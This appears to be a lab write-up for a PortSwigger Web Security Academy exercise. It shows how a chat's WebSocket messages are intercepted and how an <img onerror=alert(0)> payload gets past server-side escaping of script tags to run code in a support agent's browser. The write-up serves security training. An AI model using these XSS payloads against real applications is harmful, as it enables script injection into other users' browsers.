---
title: "WebSocket Message Manipulation | PortSwigger"
description: >-
  WebSocket Message Manipulation notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: plug
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# WebSocket Message Manipulation

### Manipulating WebSocket Messages to Exploit Vulnerabilities

This online shop has a real-time **chat feature** implemented using **WebSockets**. /
Messages sent by the user are displayed instantly in the browser of a **support agent**. /
The lab's goal is to **start a `alert()`** popup in the agent browser by manipulating a WebSocket message.

A chat field is available on the app.

<figure><img src="../../.gitbook/assets/{4BB30044-5EE6-47A0-B6F3-F645051D0B20}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{36CF1F66-78CE-403E-A5F0-FF2734D3448E}.png" alt=""><figcaption></figcaption></figure>

By inspecting traffic, messages are sent via WebSocket as follows:

```json
{
    "user":"You",
    "content":"hi"
}
```

**Filtering test**

Try to send the following payload via the chat:

```javascript
<script>alert(0)</script>
```

Result observed:/
The content is ** escaped on the server side** and interpreted as text:

```javascript
&lt;script&gt;alert(0)&lt;/script&gt;
```

<figure><img src="../../.gitbook/assets/{25FE3FD3-7F35-4E9A-88AF-375EB6C95410}.png" alt=""><figcaption></figcaption></figure>

This indicates the presence of basic filtering against `<script>` tags.

**Contouring filtering**

A WebSocket message containing the following payload is then sent manually:

```http
<img src=0 onerror=alert(0)>
```

The message is **forwarded directly** via the WebSocket request, without going through the usual interface controls.

<figure><img src="../../.gitbook/assets/{A183AEF0-146B-4DA5-A143-C3FA4387074B}.png" alt=""><figcaption></figcaption></figure>

When the support agent receives the message, the browser interprets the `onerror` attribute, which triggers:

* execution of `alert(0)`
* The appearance of a **popup window** in the agent browser

<figure><img src="../../.gitbook/assets/{772C48AA-30F3-46DE-AF8D-DBB33B9C5136}.png" alt=""><figcaption></figcaption></figure>
